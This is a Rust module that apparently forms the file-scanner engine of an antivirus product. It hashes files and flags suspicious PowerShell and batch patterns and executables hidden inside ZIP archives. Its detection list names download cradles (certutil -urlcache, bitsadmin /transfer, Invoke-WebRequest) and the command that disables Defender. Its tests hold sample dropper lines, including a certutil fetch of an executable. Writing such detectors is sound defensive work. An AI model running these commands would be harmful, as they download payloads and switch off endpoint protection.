//! File Scanner Engine for Syborf Sentinel™.
//!
//! Supports recursive traversal, parallel worker-thread pools, SHA-256 hashing,
//! static pattern matching, and safe archive-header inspection across
//! `EXE`, `DLL`, `PS1`, `BAT`, and `ZIP` artifacts.

use sentinel_ipc::{Finding, Verdict, MAX_SCAN_PAYLOAD_BYTES};
use sentinel_worker::{scanner, sha256};
use std::fs::{self, File};
use std::io::{self, Read};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};

const MAX_ZIP_ENTRIES: usize = 512;

/// File categories recognized by the scanner.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FileKind {
    Exe,
    Dll,
    Ps1,
    Bat,
    Zip,
    Other,
}

impl FileKind {
    /// Determines [`FileKind`] from file extension (case-insensitive).
    pub fn from_path(path: &Path) -> Self {
        let ext = path
            .extension()
            .and_then(|e| e.to_str())
            .map(str::to_ascii_lowercase);
        match ext.as_deref() {
            Some("exe") => Self::Exe,
            Some("dll") => Self::Dll,
            Some("ps1") => Self::Ps1,
            Some("bat") | Some("cmd") => Self::Bat,
            Some("zip") => Self::Zip,
            _ => Self::Other,
        }
    }

    pub fn as_str(self) -> &'static str {
        match self {
            Self::Exe => "EXE",
            Self::Dll => "DLL",
            Self::Ps1 => "PS1",
            Self::Bat => "BAT",
            Self::Zip => "ZIP",
            Self::Other => "OTHER",
        }
    }
}

/// Summary of an individual file scan.
#[derive(Debug, Clone)]
pub struct FileScanReport {
    pub path: PathBuf,
    pub kind: FileKind,
    pub sha256_hex: String,
    pub verdict: Verdict,
    pub risk_score: u8,
    pub entropy: f64,
    pub archive_entries: Vec<String>,
    pub findings: Vec<Finding>,
}

/// Enumerates target files under `root` (skipping symlinks).
pub fn collect_targets(root: &Path, recursive: bool) -> io::Result<Vec<PathBuf>> {
    let mut out = Vec::new();
    collect_recursive(root, recursive, &mut out)?;
    Ok(out)
}

fn collect_recursive(path: &Path, recursive: bool, out: &mut Vec<PathBuf>) -> io::Result<()> {
    let meta = fs::metadata(path)?;
    if meta.is_file() {
        out.push(path.to_path_buf());
        return Ok(());
    }
    if meta.is_dir() {
        for entry in fs::read_dir(path)? {
            let entry = entry?;
            let p = entry.path();
            let sym = fs::symlink_metadata(&p)?;
            if sym.file_type().is_symlink() {
                continue;
            }
            if sym.is_file() {
                out.push(p);
            } else if recursive && sym.is_dir() {
                collect_recursive(&p, true, out)?;
            }
        }
    }
    Ok(())
}

/// Scans a single file on disk using bounded reads and extension-aware inspection.
pub fn scan_single_file(path: &Path) -> io::Result<FileScanReport> {
    let meta = fs::metadata(path)?;
    if meta.len() as usize > MAX_SCAN_PAYLOAD_BYTES {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("file exceeds {MAX_SCAN_PAYLOAD_BYTES} byte limit"),
        ));
    }
    let mut f = File::open(path)?;
    let mut data = Vec::with_capacity(meta.len() as usize);
    f.read_to_end(&mut data)?;
    Ok(scan_bytes(path, &data))
}

/// Inspects an in-memory buffer associated with `path`.
pub fn scan_bytes(path: &Path, data: &[u8]) -> FileScanReport {
    let kind = FileKind::from_path(path);
    let display = path.display().to_string();
    let base = scanner::analyze_bytes(1, &display, data);

    let mut findings = base.findings;
    let mut score: u16 = u16::from(base.risk_score);
    let mut archive_entries = Vec::new();

    match kind {
        FileKind::Ps1 | FileKind::Bat => {
            inspect_script_patterns(kind, data, &mut findings, &mut score);
        }
        FileKind::Zip => {
            archive_entries = inspect_zip_local_headers(data, &mut findings, &mut score);
        }
        FileKind::Exe | FileKind::Dll | FileKind::Other => {}
    }

    let capped = score.min(100) as u8;
    let verdict = if base.verdict == Verdict::Unparseable {
        Verdict::Unparseable
    } else if capped >= 70 {
        Verdict::Malicious
    } else if capped >= 30 {
        Verdict::Suspicious
    } else {
        Verdict::Clean
    };

    FileScanReport {
        path: path.to_path_buf(),
        kind,
        sha256_hex: if base.sha256_hex.is_empty() {
            sha256::digest_hex(data)
        } else {
            base.sha256_hex
        },
        verdict,
        risk_score: capped,
        entropy: base.entropy,
        archive_entries,
        findings,
    }
}

/// Scans `paths` in parallel using `jobs` worker threads.
pub fn scan_parallel(paths: &[PathBuf], jobs: usize) -> Vec<io::Result<FileScanReport>> {
    if paths.is_empty() {
        return Vec::new();
    }
    let workers = jobs.max(1).min(paths.len()).min(16);
    if workers == 1 {
        return paths.iter().map(|p| scan_single_file(p)).collect();
    }

    let next_idx = AtomicUsize::new(0);
    let results: Vec<std::sync::Mutex<Option<io::Result<FileScanReport>>>> = (0..paths.len())
        .map(|_| std::sync::Mutex::new(None))
        .collect();

    std::thread::scope(|s| {
        for _ in 0..workers {
            s.spawn(|| loop {
                let idx = next_idx.fetch_add(1, Ordering::Relaxed);
                if idx >= paths.len() {
                    break;
                }
                let res = scan_single_file(&paths[idx]);
                *results[idx].lock().expect("result mutex poisoned") = Some(res);
            });
        }
    });

    results
        .into_iter()
        .map(|m| {
            m.into_inner()
                .expect("result mutex poisoned")
                .expect("slot filled")
        })
        .collect()
}

fn inspect_script_patterns(
    kind: FileKind,
    data: &[u8],
    findings: &mut Vec<Finding>,
    score: &mut u16,
) {
    let text = String::from_utf8_lossy(data).to_ascii_lowercase();
    let patterns: &[(&str, &str, u8)] = &[
        ("SCRIPT.PS_HIDDEN_NOP", "-w hidden", 35),
        ("SCRIPT.DOWNLOAD_CRADLE", "invoke-webrequest", 30),
        ("SCRIPT.BITSADMIN_TRANSFER", "bitsadmin /transfer", 40),
        ("SCRIPT.CERTUTIL_URLCACHE", "certutil -urlcache", 45),
        (
            "SCRIPT.DISABLE_DEFENDER",
            "set-mppreference -disablerealtimemonitoring",
            55,
        ),
    ];

    for &(code, needle, weight) in patterns {
        if text.contains(needle) {
            findings.push(Finding {
                code: code.into(),
                severity: weight,
                detail: format!(
                    "{} script matched suspicious pattern '{}'",
                    kind.as_str(),
                    needle
                ),
            });
            *score += u16::from(weight);
        }
    }
}

/// Safely walks ZIP local file headers (`PK\x03\x04`) without decompressing untrusted payloads.
fn inspect_zip_local_headers(
    data: &[u8],
    findings: &mut Vec<Finding>,
    score: &mut u16,
) -> Vec<String> {
    let mut entries = Vec::new();
    let mut off = 0usize;

    while off + 30 <= data.len() && entries.len() < MAX_ZIP_ENTRIES {
        if &data[off..off + 4] != b"PK\x03\x04" {
            break;
        }
        let flags = u16::from_le_bytes([data[off + 6], data[off + 7]]);
        let comp_size = u32::from_le_bytes([
            data[off + 18],
            data[off + 19],
            data[off + 20],
            data[off + 21],
        ]) as usize;
        let name_len = u16::from_le_bytes([data[off + 26], data[off + 27]]) as usize;
        let extra_len = u16::from_le_bytes([data[off + 28], data[off + 29]]) as usize;

        let name_start = off + 30;
        let Some(name_end) = name_start.checked_add(name_len) else {
            break;
        };
        if name_end > data.len() {
            break;
        }
        let name = String::from_utf8_lossy(&data[name_start..name_end]).into_owned();
        let lower = name.to_ascii_lowercase();

        if lower.ends_with(".exe")
            || lower.ends_with(".dll")
            || lower.ends_with(".ps1")
            || lower.ends_with(".bat")
        {
            let encrypted = (flags & 0x0001) != 0;
            let weight = if encrypted { 45 } else { 20 };
            findings.push(Finding {
                code: if encrypted {
                    "ARCHIVE.ENCRYPTED_EXECUTABLE".into()
                } else {
                    "ARCHIVE.CONTAINS_EXECUTABLE".into()
                },
                severity: weight,
                detail: format!("ZIP archive contains script/executable entry '{name}'"),
            });
            *score += u16::from(weight);
        }

        entries.push(name);
        let Some(next) = name_end
            .checked_add(extra_len)
            .and_then(|v| v.checked_add(comp_size))
        else {
            break;
        };
        if next <= off {
            break;
        }
        off = next;
    }

    entries
}

#[cfg(test)]
mod tests {
    use super::*;

    fn minimal_zip_with_entry(filename: &str, encrypted: bool) -> Vec<u8> {
        let mut out = Vec::new();
        out.extend_from_slice(b"PK\x03\x04");
        out.extend_from_slice(&20u16.to_le_bytes()); // version
        out.extend_from_slice(&(if encrypted { 1u16 } else { 0u16 }).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // store
        out.extend_from_slice(&0u32.to_le_bytes()); // time/date
        out.extend_from_slice(&0u32.to_le_bytes()); // crc
        out.extend_from_slice(&4u32.to_le_bytes()); // comp size
        out.extend_from_slice(&4u32.to_le_bytes()); // uncomp size
        out.extend_from_slice(&(filename.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // extra len
        out.extend_from_slice(filename.as_bytes());
        out.extend_from_slice(b"TEST");
        out
    }

    #[test]
    fn scans_ps1_bat_and_zip_safely() {
        let ps = scan_bytes(
            Path::new("dropper.ps1"),
            b"powershell -w hidden -EncodedCommand SQBFAFgA; Invoke-Expression $x",
        );
        assert_eq!(ps.kind, FileKind::Ps1);
        assert_eq!(ps.verdict, Verdict::Malicious);

        let zip = minimal_zip_with_entry("invoice.pdf.exe", true);
        let zrep = scan_bytes(Path::new("bundle.zip"), &zip);
        assert_eq!(zrep.kind, FileKind::Zip);
        assert_eq!(zrep.archive_entries, vec!["invoice.pdf.exe"]);
        assert_eq!(zrep.verdict, Verdict::Suspicious);
    }

    #[test]
    fn parallel_scan_processes_multiple_files() {
        let dir = std::env::temp_dir().join(format!("sentinel_scanner_par_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        let f1 = dir.join("clean.bat");
        let f2 = dir.join("bad.bat");
        fs::write(&f1, b"@echo off\necho hello").unwrap();
        fs::write(
            &f2,
            b"certutil -urlcache -f http://example.invalid/a.exe\nbitsadmin /transfer j",
        )
        .unwrap();

        let targets = collect_targets(&dir, true).unwrap();
        let reports = scan_parallel(&targets, 2);
        assert_eq!(reports.len(), 2);
        assert!(reports
            .iter()
            .any(|r| r.as_ref().unwrap().verdict == Verdict::Malicious));

        let _ = fs::remove_dir_all(&dir);
    }
}
